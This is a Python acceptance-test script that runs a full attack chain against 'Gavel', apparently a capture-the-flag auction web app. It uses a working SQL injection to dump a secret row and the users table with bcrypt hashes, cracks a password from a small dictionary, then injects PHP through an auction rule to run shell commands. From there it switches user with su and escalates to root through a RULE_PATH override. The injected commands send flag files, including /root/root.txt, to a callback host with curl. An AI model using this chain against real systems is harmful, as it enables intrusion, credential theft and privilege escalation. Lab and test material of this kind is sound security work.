#!/usr/bin/env python3
"""Independent network attacker for the Gavel four-Flag acceptance."""
import crypt
import html
import http.server
import os
import re
import threading
import time
import urllib.parse
import urllib.request
import http.cookiejar

EXPECTED = {
    "flag01": os.environ["EXPECTED_FLAG01"],
    "web": os.environ["EXPECTED_WEB_FLAG"],
    "user": os.environ["EXPECTED_USER_FLAG"],
    "root": os.environ["EXPECTED_ROOT_FLAG"],
}
TARGET = os.environ.get("TARGET_URL", "http://gavel-target")
CALLBACK = "http://gavel-attacker:8000/cb"
received = {}

class Callback(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        values = urllib.parse.parse_qs(urllib.parse.urlsplit(self.path).query)
        if "flag" in values:
            received[values["flag"][0].strip()] = True
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def log_message(self, *_):
        pass

server = http.server.ThreadingHTTPServer(("0.0.0.0", 8000), Callback)
threading.Thread(target=server.serve_forever, daemon=True).start()
time.sleep(0.2)

jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
def request(path, data=None):
    url = TARGET + path
    payload = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=payload, headers={"User-Agent":"Gavel-Acceptance/1.0"})
    with opener.open(req, timeout=15) as response:
        return response.read().decode("utf-8", "replace")

def assert_callback(key):
    expected = EXPECTED[key]
    for _ in range(30):
        if expected in received:
            return
        time.sleep(0.2)
    raise RuntimeError(f"Did not receive {key} Flag callback")

def table_values(page):
    return [html.unescape(x) for x in re.findall(r"<td>(.*?)</td>", page, re.S)]

def sqli(expression):
    params = {
        "sort": r"\?;-- -",
        "user_id": "x` FROM (" + expression + ")y;-- -",
    }
    return request("/inventory.php?" + urllib.parse.urlencode(params))

def login(username, password):
    request("/login.php", {"username": username, "password": password})

def set_rule(rule):
    request("/admin.php", {"auction_id":"1", "rule":rule, "message":"Rule accepted"})
def bid(amount):
    request("/includes/bid_handler.php", {"auction_id":"1", "bid_amount":str(amount)})

# Register a normal account and reach the authenticated inventory endpoint.
request("/register.php", {"username":"student", "password":"student-pass-2026"})
login("student", "student-pass-2026")

# Flag 01: extract the private challenge row using the original PDO identifier/placeholder flaw.
page = sqli("SELECT flag AS `'x FROM challenge_secrets WHERE name=0x696e76656e746f72795f6175646974")
values = table_values(page)
flag01 = next((v for v in values if v.startswith("TTP{")), None)
if flag01 != EXPECTED["flag01"]:
    raise RuntimeError(f"SQLi returned unexpected Flag 01: {values!r}")

# Use the same injection to retrieve the auctioneer bcrypt hash, then crack the small
# known lab dictionary with the system crypt implementation.
page = sqli("SELECT concat(username,0x3a,password) AS `'x FROM users")
values = table_values(page)
row = next((v for v in values if v.startswith("auctioneer:")), None)
if not row:
    raise RuntimeError(f"Could not extract auctioneer record: {values!r}")
password_hash = row.split(":", 1)[1]
password = next((candidate for candidate in ("password","auctioneer","midnight1","letmein")
                 if crypt.crypt(candidate, password_hash) == password_hash), None)
if password != "midnight1":
    raise RuntimeError("Could not recover the intended auctioneer password from the extracted bcrypt hash")

# Flag 02: update the real auction rule and trigger it through a normal bid request.
login("auctioneer", password)
rule = "$f=trim(file_get_contents('/opt/gavel/flags/web.txt')); file_get_contents('" + CALLBACK + "?flag='.urlencode($f)); return true;"
set_rule(rule)
bid(101)
assert_callback("web")

# Flag 03: use the recovered credential with native su from the www-data execution context.
user_rule = "system(\"printf '%s\\n' '" + password + "' | su -s /bin/sh auctioneer -c 'cat /home/auctioneer/user.txt | curl -fsS -G --data-urlencode flag@- " + CALLBACK + "'\"); return true;"
set_rule(user_rule)
bid(102)
assert_callback("user")

# Flag 04: create a readable permissive ini and YAML submission as www-data, then invoke
# the actual native client as auctioneer. gaveld executes the rule as root using RULE_PATH.
root_rule = (
    "$ini=\"engine=On\\nopen_basedir=\\ndisable_functions=\\n\";"
    "file_put_contents('/dev/shm/gavel.ini',$ini);"
    "$yaml=\"name: Root Proof\\ndescription: Verify privileged rule\\nimage: https://example.invalid/root.png\\nprice: 10000\\nrule_msg: accepted\\nrule: |\\n  system('curl -fsS -G --data-urlencode flag@/root/root.txt " + CALLBACK + "');\\n  return true;\\n\";"
    "file_put_contents('/dev/shm/root.yaml',$yaml);"
    "system(\"printf '%s\\n' '" + password + "' | su -s /bin/sh auctioneer -c 'RULE_PATH=/dev/shm/gavel.ini /usr/local/bin/gavel-util submit /dev/shm/root.yaml'\");"
    "return true;"
)
set_rule(root_rule)
bid(103)
assert_callback("root")

for key, value in EXPECTED.items():
    if value not in received:
        raise RuntimeError(f"Flag callback missing: {key}")
print("PASS: Gavel SQLi -> Runkit www-data -> su auctioneer -> RULE_PATH/gaveld root; all four exact Flags verified")
server.shutdown()
